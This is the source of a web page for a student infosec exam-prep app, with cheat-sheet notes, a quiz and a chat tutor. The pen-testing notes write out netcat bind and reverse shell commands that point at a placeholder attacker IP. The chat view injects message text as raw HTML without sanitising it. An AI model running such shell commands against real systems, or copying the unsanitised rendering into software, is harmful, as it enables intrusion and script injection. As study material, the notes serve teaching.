'use client';
import { useState, useRef, useEffect } from 'react';

const TOPICS = ['All Topics', 'CIA Triad', 'Cryptography', 'Networks', 'Hacker Attacks', 'Malware', 'Pen Testing', 'Kill Chain / IR'];

const NOTES = {
  'CIA Triad': [
    { title: 'Confidentiality', points: ['Ensuring data is hidden from unauthorized users', 'Enforced through encryption', 'Violated by: packet sniffing, breaking encryption, human error'] },
    { title: 'Integrity', points: ['Accuracy & completeness — data not modified in transit', 'Enforced through hashing (one-way fixed-length output)', 'Violated by: MitM modification during transit'] },
    { title: 'Availability', points: ['Data accessible when required', 'Enforced through redundancy (multiple servers)', 'Violated by: DoS attacks, hardware failures'] },
    { title: 'Information States', points: ['In Transit: moving across a network', 'At Rest: stored on disk/DB/USB/cloud', 'In Use: being processed or accessed in memory'] },
  ],
  'Cryptography': [
    { title: 'Symmetric (Private Key)', points: ['Same key for encrypt & decrypt', 'Examples: AES, DES, 3DES, Blowfish, ChaCha20', 'Fast — good for bulk data (files, VPNs, DBs)', 'Problem: N×(N-1)/2 keys needed for N users (100 users = 4,950 keys)', 'AES uses 128, 192, or 256-bit keys'] },
    { title: 'Asymmetric (Public Key)', points: ['Public key encrypts → Private key decrypts', 'Examples: RSA, ECC, DSA, ElGamal', '100–1000× slower than symmetric', 'Scalable: only 2 keys per user', 'Diffie-Hellman = key exchange; RSA/ECC = encryption', 'Encrypting with private key = digital signature (not secrecy)'] },
    { title: 'Hashing & Salting', points: ['One-way fixed-length output from any input', 'Used for integrity checking — hash travels with data', 'Passwords stored as hashes, never plaintext', 'Rainbow tables = precomputed hash→password lookups', 'Salt = random string added before hashing → defeats rainbow tables'] },
    { title: 'Key Comparison', points: ['Symmetric: fast, same key, scaling problem', 'Asymmetric: slow, key pair, designed for public networks', 'Hybrid: use asymmetric to exchange symmetric key, then switch to symmetric for speed (used in TLS)'] },
  ],
  'Networks': [
    { title: 'TCP/IP Stack Layers', points: ['Application: HTTP(80), HTTPS(443), FTP(21), SMTP(25), SSH(22), Telnet(23), DNS(53)', 'Transport: TCP (reliable, ACKs) vs UDP (fast, no ACKs)', 'Network: IP routing, ICMP (ping/traceroute)', 'Link: MAC addresses (48-bit), switches', 'Physical: wires/wireless'] },
    { title: 'TCP vs UDP', points: ['TCP: reliable, ordered, connection-oriented. Email, banking, downloads.', 'UDP: unreliable, fast, fire-and-forget. Streaming, gaming, DNS queries.', 'Socket = IP address + Port number', 'First 1024 ports reserved'] },
    { title: 'Security Protocols', points: ['HTTPS = HTTP + TLS (port 443). SSL is deprecated.', 'TLS: authentication + encryption + integrity', 'IPSec Transport Mode: encrypts payload only (app-to-app)', 'IPSec Tunnel Mode: encrypts entire IP packet (used in VPNs)', 'SSH (22): encrypted remote shell. Telnet (23): plaintext — insecure!'] },
    { title: 'Firewalls & NAT', points: ['NAT: single public IP for thousands of internal systems. Hides private IPs.', 'Firewall ACL rules: filter by src IP, dest IP, port, protocol', 'Stateless: explicit inbound + outbound rules needed', 'Stateful: auto-creates return rules for outgoing traffic'] },
  ],
  'Hacker Attacks': [
    { title: 'Password Attacks', points: ['Brute Force: tries all combinations. Defenses: lockout, CAPTCHA, strong policy.', 'Dictionary Attack: exploits common passwords (123456, qwerty, password)', 'Passwords always stored as hashes — never plaintext', 'Rainbow Tables: defeated by salting', 'Online brute force: slow + gets locked out. Offline: fast with stolen DB.'] },
    { title: 'DoS & DDoS', points: ['DoS: single source floods target — easy to block (one IP)', 'DDoS: multiple IPs via botnet — hard to differentiate from real traffic', 'Botnet: network of compromised systems controlled by attacker', 'Prevention: load balancing, ML anomaly detection, IP blacklisting, CDNs (CloudFlare)'] },
    { title: 'Network Attacks', points: ['DNS Poisoning: inject false DNS records — victim redirected to malicious site', 'DNS Reflection: spoof victim IP, flood DNS servers → replies hit victim', 'SMURF: like DNS reflection but uses ICMP (network layer, not application)', 'Teardrop: malformed IP fragments → crashes old OSes on reassembly', 'MitM: intercepts traffic. Techniques: IP spoofing, DNS spoofing, SSL hijacking'] },
    { title: 'Social Engineering', points: ['Humans = weakest link. 80%+ of breaches start with phishing.', 'Exploits: legitimacy, urgency, social ties', 'Phishing: generic fake emails with malicious links', 'Whaling: targeted phishing impersonating senior executives (CEO → HR)', 'Vishing: voice phishing. Smishing: SMS phishing.'] },
  ],
  'Malware': [
    { title: 'Virus vs Worm vs Trojan', points: ['Virus: attaches to files, needs host to run, replicates & destroys', 'Worm: self-replicating, no host needed, spreads over networks', 'Trojan: disguised as legitimate software. RAT = Remote Access Trojan.'] },
    { title: 'Virus Types', points: ['Boot Sector: infects boot loader, loads before kernel', 'Macro: infects MS Office VBA scripts', 'Stealth: renames/moves itself, corrupts OS processes to hide from AV', 'Polymorphic: changes its own code to evade detection', 'Encrypted: encrypts itself'] },
    { title: 'Other Malware Types', points: ['Spyware: collects browsing habits, credentials, screenshots without consent', 'Ransomware: encrypts files, demands payment for decryption key', 'Logic Bomb: triggered by event (time/condition). Usually insider threat.', 'Rootkit: hidden privileged access, conceals other malware. Requires full OS rebuild to remove.'] },
    { title: 'Malware Delivery', points: ['Two-step: Dropper (small footprint) → downloads real malware', 'Infiltration: phishing email, malicious websites (drive-by), untrusted software', 'RAT actions: keylogging, screenshots, screen recording, DDoS, disable AV'] },
  ],
  'Pen Testing': [
    { title: 'Phase 1: Reconnaissance', points: ['Passive: OSINT, whois, social media — no direct contact, no footprint', 'Active: port scanning, vulnerability scanning — leaves footprint in logs'] },
    { title: 'Phase 2: Scanning', points: ['Nmap: port scanner, OS detection, service versions', 'OpenVAS: vulnerability scanner', 'Netdiscover: network discovery', 'Searchsploit: search exploit database'] },
    { title: 'Phase 3: Initial Access', points: ['Phishing: deceive users into providing credentials or downloading malware', 'Exploiting Vulnerabilities: known weaknesses in software/hardware', 'Brute Force: guess passwords by trial and error', 'Social Engineering: manipulate people to divulge info'] },
    { title: 'Shells', points: ['Bind Shell: listener on TARGET. Attacker connects to target. May fail — firewalls block inbound.', 'Reverse Shell: listener on ATTACKER. Target connects to attacker. Bypasses firewall!', 'Netcat bind: nc -lvp 4444 -e /bin/sh (on target)', 'Netcat reverse: nc <attacker_IP> 4444 -e /bin/sh (on target)'] },
  ],
  'Kill Chain / IR': [
    { title: 'Cyber Kill Chain (7 Phases)', points: ['1. Reconnaissance: gather info (passive/active)', '2. Weaponization: create malware targeting vulnerabilities', '3. Delivery: phishing, USB drops, open ports', '4. Exploitation: execute exploit, gain initial access', '5. Installation: dropper → backdoor, lateral movement', '6. C2 (Command & Control): communicate with compromised systems', '7. Action on Objectives: exfiltrate data, deploy ransomware, sabotage'] },
    { title: 'Target Breach Case Study', points: ['Recon: attacked Fazio Mechanical (HVAC vendor with remote access to Target)', 'Weaponization: Zeus banking trojan + Black OPS memory scraper', 'Delivery: phishing email to Fazio employee', 'Installation: lateral movement across Target network', 'C2: encrypted tunnel to hide from security tools', 'Action: RAM scrapers on 1800 POS terminals during holiday season'] },
    { title: 'Incident Response Lifecycle (6 Phases)', points: ['1. Preparation: IR plan, team roles, jump bag, mock drills — MOST IMPORTANT', '2. Identification: is this an incident? classify, collect IoCs, document', '3. Containment: isolate systems, block IPs, memory dumps, patch', '4. Eradication: remove malware/backdoors, restore from backups', '5. Recovery: monitor, validate, install patches, document', '6. Lessons Learned: root cause analysis, harden defenses, training'] },
  ],
};

const QUIZ = [
  { q: 'What are the 3 CIA triad components and how is each enforced?', a: 'Confidentiality → encryption | Integrity → hashing | Availability → redundancy' },
  { q: 'How many symmetric keys are needed for 100 users?', a: '[100 × 99] / 2 = 4,950 keys. This is why asymmetric crypto exists.' },
  { q: 'What is the difference between DoS and DDoS?', a: 'DoS = single source (easy to block). DDoS = multiple IPs via botnet (hard to block).' },
  { q: 'Name all 7 Cyber Kill Chain phases in order.', a: '1.Recon 2.Weaponization 3.Delivery 4.Exploitation 5.Installation 6.C2 7.Action on Objectives' },
  { q: 'Difference between a virus and a worm?', a: 'Virus attaches to files and needs a host to run. Worm is self-replicating and spreads independently over networks.' },
  { q: 'Ports: HTTP, HTTPS, SSH, Telnet, FTP, SMTP, DNS?', a: 'HTTP:80, HTTPS:443, SSH:22, Telnet:23, FTP:21, SMTP:25, DNS:53' },
  { q: 'What is privilege creep?', a: 'Accumulating access rights as roles change without revoking old privileges. Prevented by periodic access reviews and job rotation.' },
  { q: 'IPSec Transport Mode vs Tunnel Mode?', a: 'Transport: encrypts payload only (app-to-app). Tunnel: encrypts entire IP packet (used for VPNs).' },
  { q: 'What is a rainbow table and how does salting defeat it?', a: 'Rainbow tables are precomputed hash→password lookups. Salting adds a random string before hashing, so stored hash ≠ precomputed value.' },
  { q: 'What is the most important IR phase and why?', a: 'Preparation — without plans, trained teams, and tools already in place, all other phases will be chaotic.' },
  { q: 'What makes SMURF different from DNS reflection?', a: 'Both use spoofed IPs for reflection/amplification. DNS reflection = application layer. SMURF = network layer (ICMP ping).' },
  { q: 'Difference between phishing and whaling?', a: 'Phishing = generic fake emails to many targets. Whaling = targeted phishing impersonating senior executives.' },
];

export default function Home() {
  const [activeTab, setActiveTab] = useState('chat');
  const [activeTopic, setActiveTopic] = useState('All Topics');
  const [messages, setMessages] = useState([
    { role: 'assistant', content: "Hey! I'm your InfoSec tutor for tonight 🎯\n\nI've studied all 12 lectures from your COMP 421 course at FC College. Ask me anything — from CIA triad to Metasploit, from AES to DDoS prevention.\n\nTry: *\"Explain the difference between symmetric and asymmetric encryption\"* or *\"What are the 7 stages of the Cyber Kill Chain?\"*" }
  ]);
  const [input, setInput] = useState('');
  const [loading, setLoading] = useState(false);
  const [revealed, setRevealed] = useState({});
  const bottomRef = useRef(null);

  useEffect(() => {
    bottomRef.current?.scrollIntoView({ behavior: 'smooth' });
  }, [messages]);

  async function sendMessage(text) {
    const msg = text || input.trim();
    if (!msg) return;
    setInput('');
    const newMessages = [...messages, { role: 'user', content: msg }];
    setMessages(newMessages);
    setLoading(true);
    try {
      const res = await fetch('/api/chat', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ messages: newMessages.map(m => ({ role: m.role, content: m.content })) }),
      });
      const data = await res.json();
      const reply = data.content?.[0]?.text || 'Sorry, something went wrong.';
      setMessages([...newMessages, { role: 'assistant', content: reply }]);
    } catch {
      setMessages([...newMessages, { role: 'assistant', content: 'Network error. Check your connection.' }]);
    }
    setLoading(false);
  }

  const visibleTopics = activeTopic === 'All Topics'
    ? Object.entries(NOTES)
    : Object.entries(NOTES).filter(([k]) => k === activeTopic);

  return (
    <>
      <style>{`
        @import url('https://fonts.googleapis.com/css2?family=JetBrains+Mono:wght@400;500;700&family=DM+Sans:wght@400;500;600&display=swap');
        *, *::before, *::after { box-sizing: border-box; margin: 0; padding: 0; }
        :root {
          --bg: #0a0e1a;
          --surface: #111827;
          --surface2: #1a2235;
          --border: rgba(255,255,255,0.08);
          --accent: #6366f1;
          --accent2: #22d3ee;
          --text: #f1f5f9;
          --muted: #94a3b8;
          --green: #4ade80;
          --red: #f87171;
          --amber: #fbbf24;
        }
        html, body { background: var(--bg); color: var(--text); font-family: 'DM Sans', sans-serif; height: 100%; }
        .mono { font-family: 'JetBrains Mono', monospace; }
        .app { display: flex; flex-direction: column; height: 100vh; max-width: 1100px; margin: 0 auto; }
        header { padding: 1rem 1.5rem; border-bottom: 1px solid var(--border); display: flex; align-items: center; justify-content: space-between; flex-shrink: 0; }
        .logo { font-family: 'JetBrains Mono', monospace; font-weight: 700; font-size: 1.1rem; color: var(--accent); display: flex; align-items: center; gap: 8px; }
        .logo-dot { width: 8px; height: 8px; border-radius: 50%; background: var(--accent2); animation: pulse 2s infinite; }
        @keyframes pulse { 0%,100%{opacity:1} 50%{opacity:0.4} }
        .badge { background: var(--accent); color: white; font-size: 10px; font-family: 'JetBrains Mono', monospace; padding: 3px 8px; border-radius: 4px; letter-spacing: 0.05em; }
        .meta { font-size: 12px; color: var(--muted); }
        nav { display: flex; gap: 4px; padding: 0.75rem 1.5rem; border-bottom: 1px solid var(--border); flex-shrink: 0; }
        .nav-btn { padding: 6px 16px; border-radius: 6px; border: 1px solid transparent; cursor: pointer; font-size: 13px; font-family: 'DM Sans', sans-serif; font-weight: 500; background: transparent; color: var(--muted); transition: all 0.15s; }
        .nav-btn:hover { color: var(--text); background: var(--surface2); }
        .nav-btn.active { background: var(--accent); color: white; border-color: var(--accent); }
        .main { flex: 1; overflow: hidden; display: flex; flex-direction: column; }

        /* CHAT */
        .chat-wrap { display: flex; flex-direction: column; height: 100%; }
        .chat-msgs { flex: 1; overflow-y: auto; padding: 1.5rem; display: flex; flex-direction: column; gap: 1rem; }
        .chat-msgs::-webkit-scrollbar { width: 4px; }
        .chat-msgs::-webkit-scrollbar-track { background: transparent; }
        .chat-msgs::-webkit-scrollbar-thumb { background: var(--border); border-radius: 2px; }
        .msg { display: flex; gap: 10px; max-width: 80%; }
        .msg.user { align-self: flex-end; flex-direction: row-reverse; }
        .avatar { width: 32px; height: 32px; border-radius: 8px; display: flex; align-items: center; justify-content: center; font-size: 13px; font-weight: 700; flex-shrink: 0; font-family: 'JetBrains Mono', monospace; }
        .avatar.ai { background: var(--accent); color: white; }
        .avatar.user { background: var(--surface2); color: var(--accent2); border: 1px solid var(--border); }
        .bubble { padding: 10px 14px; border-radius: 12px; font-size: 14px; line-height: 1.65; }
        .bubble.ai { background: var(--surface); border: 1px solid var(--border); color: var(--text); border-radius: 12px 12px 12px 4px; }
        .bubble.user { background: var(--accent); color: white; border-radius: 12px 12px 4px 12px; }
        .bubble em { color: var(--accent2); font-style: italic; }
        .bubble strong { color: var(--amber); font-weight: 600; }
        .error { color: var(--red); }
        .typing { display: flex; gap: 4px; align-items: center; padding: 4px 0; }
        .typing span { width: 6px; height: 6px; border-radius: 50%; background: var(--muted); animation: bounce 1.2s infinite; }
        .typing span:nth-child(2) { animation-delay: 0.2s; }
        .typing span:nth-child(3) { animation-delay: 0.4s; }
        @keyframes bounce { 0%,80%,100%{transform:translateY(0)} 40%{transform:translateY(-6px)} }
        .chat-input { padding: 1rem 1.5rem; border-top: 1px solid var(--border); display: flex; gap: 10px; flex-shrink: 0; }
        .chat-input input { flex: 1; background: var(--surface); border: 1px solid var(--border); border-radius: 8px; padding: 10px 14px; color: var(--text); font-family: 'DM Sans', sans-serif; font-size: 14px; outline: none; transition: border-color 0.15s; }
        .chat-input input:focus { border-color: var(--accent); }
        .chat-input input::placeholder { color: var(--muted); }
        .send-btn { background: var(--accent); color: white; border: none; border-radius: 8px; padding: 10px 20px; cursor: pointer; font-family: 'DM Sans', sans-serif; font-size: 14px; font-weight: 600; transition: opacity 0.15s; }
        .send-btn:hover { opacity: 0.85; }
        .send-btn:disabled { opacity: 0.4; cursor: not-allowed; }
        .quick-prompts { display: flex; gap: 8px; flex-wrap: wrap; padding: 0 1.5rem 0.75rem; flex-shrink: 0; }
        .qp { background: var(--surface2); border: 1px solid var(--border); color: var(--muted); font-size: 12px; padding: 4px 10px; border-radius: 20px; cursor: pointer; transition: all 0.15s; white-space: nowrap; }
        .qp:hover { color: var(--text); border-color: var(--accent); }

        /* NOTES */
        .notes-wrap { height: 100%; overflow-y: auto; padding: 1.5rem; }
        .notes-wrap::-webkit-scrollbar { width: 4px; }
        .notes-wrap::-webkit-scrollbar-thumb { background: var(--border); }
        .topic-filters { display: flex; gap: 6px; flex-wrap: wrap; margin-bottom: 1.5rem; }
        .tf { background: transparent; border: 1px solid var(--border); color: var(--muted); font-size: 12px; padding: 4px 12px; border-radius: 20px; cursor: pointer; font-family: 'DM Sans', sans-serif; transition: all 0.15s; }
        .tf:hover { color: var(--text); }
        .tf.active { background: var(--accent); color: white; border-color: var(--accent); }
        .topic-section { margin-bottom: 2rem; }
        .topic-title { font-size: 11px; font-family: 'JetBrains Mono', monospace; color: var(--accent2); letter-spacing: 0.1em; text-transform: uppercase; margin-bottom: 1rem; }
        .cards-grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(280px, 1fr)); gap: 12px; }
        .card { background: var(--surface); border: 1px solid var(--border); border-radius: 10px; padding: 14px 16px; }
        .card h4 { font-size: 13px; font-weight: 600; color: var(--accent); margin-bottom: 8px; }
        .card ul { list-style: none; display: flex; flex-direction: column; gap: 5px; }
        .card li { font-size: 12.5px; color: var(--muted); line-height: 1.5; padding-left: 12px; position: relative; }
        .card li::before { content: '→'; position: absolute; left: 0; color: var(--accent2); font-size: 10px; top: 2px; }

        /* QUIZ */
        .quiz-wrap { height: 100%; overflow-y: auto; padding: 1.5rem; }
        .quiz-wrap::-webkit-scrollbar { width: 4px; }
        .quiz-wrap::-webkit-scrollbar-thumb { background: var(--border); }
        .quiz-header { display: flex; justify-content: space-between; align-items: center; margin-bottom: 1.5rem; }
        .quiz-header h2 { font-size: 14px; font-family: 'JetBrains Mono', monospace; color: var(--accent2); }
        .reveal-all { background: transparent; border: 1px solid var(--border); color: var(--muted); font-size: 12px; padding: 4px 12px; border-radius: 6px; cursor: pointer; font-family: 'DM Sans', sans-serif; }
        .reveal-all:hover { color: var(--text); border-color: var(--accent); }
        .quiz-items { display: flex; flex-direction: column; gap: 10px; }
        .qi { background: var(--surface); border: 1px solid var(--border); border-radius: 10px; overflow: hidden; }
        .qi-q { padding: 12px 16px; cursor: pointer; display: flex; justify-content: space-between; align-items: flex-start; gap: 12px; transition: background 0.15s; }
        .qi-q:hover { background: var(--surface2); }
        .qi-q span { font-size: 13.5px; color: var(--text); line-height: 1.5; }
        .qi-toggle { font-size: 11px; color: var(--muted); white-space: nowrap; flex-shrink: 0; font-family: 'JetBrains Mono', monospace; margin-top: 2px; }
        .qi-a { padding: 10px 16px 14px; border-top: 1px solid var(--border); font-size: 13px; color: var(--green); line-height: 1.6; }
        .qi-num { display: inline-block; width: 20px; height: 20px; border-radius: 4px; background: var(--surface2); color: var(--muted); font-size: 10px; font-family: 'JetBrains Mono', monospace; text-align: center; line-height: 20px; margin-right: 8px; flex-shrink: 0; }
      `}</style>

      <div className="app">
        <header>
          <div>
            <div className="logo"><div className="logo-dot"></div>InfoSec Prep</div>
            <div className="meta mono">COMP 421 · Mid Exam · FC College</div>
          </div>
          <div className="badge">AI-POWERED</div>
        </header>

        <nav>
          {['chat', 'notes', 'quiz'].map(t => (
            <button key={t} className={`nav-btn ${activeTab === t ? 'active' : ''}`} onClick={() => setActiveTab(t)}>
              {t === 'chat' ? '💬 Ask AI Tutor' : t === 'notes' ? '📋 Cheat Sheet' : '🎯 Practice Quiz'}
            </button>
          ))}
        </nav>

        <div className="main">
          {activeTab === 'chat' && (
            <div className="chat-wrap">
              <div className="chat-msgs">
                {messages.map((m, i) => (
                  <div key={i} className={`msg ${m.role}`}>
                    <div className={`avatar ${m.role === 'assistant' ? 'ai' : 'user'}`}>{m.role === 'assistant' ? 'AI' : 'U'}</div>
                    <div className={`bubble ${m.role === 'assistant' ? 'ai' : 'user'} ${m.error ? 'error' : ''}`}
                      dangerouslySetInnerHTML={{ __html: m.content.replace(/\*([^*]+)\*/g, '<em>$1</em>').replace(/\n/g, '<br/>') }} />
                  </div>
                ))}
                {loading && (
                  <div className="msg">
                    <div className="avatar ai">AI</div>
                    <div className="bubble ai"><div className="typing"><span /><span /><span /></div></div>
                  </div>
                )}
                <div ref={bottomRef} />
              </div>
              <div className="quick-prompts">
                {['Explain CIA triad', 'Symmetric vs Asymmetric', '7 Kill Chain phases', 'Types of malware', 'IR lifecycle phases', 'What is a rainbow table?'].map(p => (
                  <button key={p} className="qp" onClick={() => sendMessage(p)}>{p}</button>
                ))}
              </div>
              <div className="chat-input">
                <input value={input} onChange={e => setInput(e.target.value)} onKeyDown={e => e.key === 'Enter' && !loading && sendMessage()} placeholder="Ask anything about InfoSec..." disabled={loading} />
                <button className="send-btn" onClick={() => sendMessage()} disabled={loading || !input.trim()}>Send</button>
              </div>
            </div>
          )}

          {activeTab === 'notes' && (
            <div className="notes-wrap">
              <div className="topic-filters">
                {TOPICS.map(t => (
                  <button key={t} className={`tf ${activeTopic === t ? 'active' : ''}`} onClick={() => setActiveTopic(t)}>{t}</button>
                ))}
              </div>
              {visibleTopics.map(([topic, sections]) => (
                <div key={topic} className="topic-section">
                  <div className="topic-title">{topic}</div>
                  <div className="cards-grid">
                    {sections.map((s, i) => (
                      <div key={i} className="card">
                        <h4>{s.title}</h4>
                        <ul>{s.points.map((p, j) => <li key={j}>{p}</li>)}</ul>
                      </div>
                    ))}
                  </div>
                </div>
              ))}
            </div>
          )}

          {activeTab === 'quiz' && (
            <div className="quiz-wrap">
              <div className="quiz-header">
                <h2>// practice_questions.exam</h2>
                <button className="reveal-all" onClick={() => { const all = {}; QUIZ.forEach((_, i) => all[i] = true); setRevealed(all); }}>reveal all</button>
              </div>
              <div className="quiz-items">
                {QUIZ.map((q, i) => (
                  <div key={i} className="qi">
                    <div className="qi-q" onClick={() => setRevealed(r => ({ ...r, [i]: !r[i] }))}>
                      <span><span className="qi-num">{i + 1}</span>{q.q}</span>
                      <span className="qi-toggle">{revealed[i] ? '[ hide ]' : '[ show ]'}</span>
                    </div>
                    {revealed[i] && <div className="qi-a">{q.a}</div>}
                  </div>
                ))}
              </div>
            </div>
          )}
        </div>
      </div>
    </>
  );
}
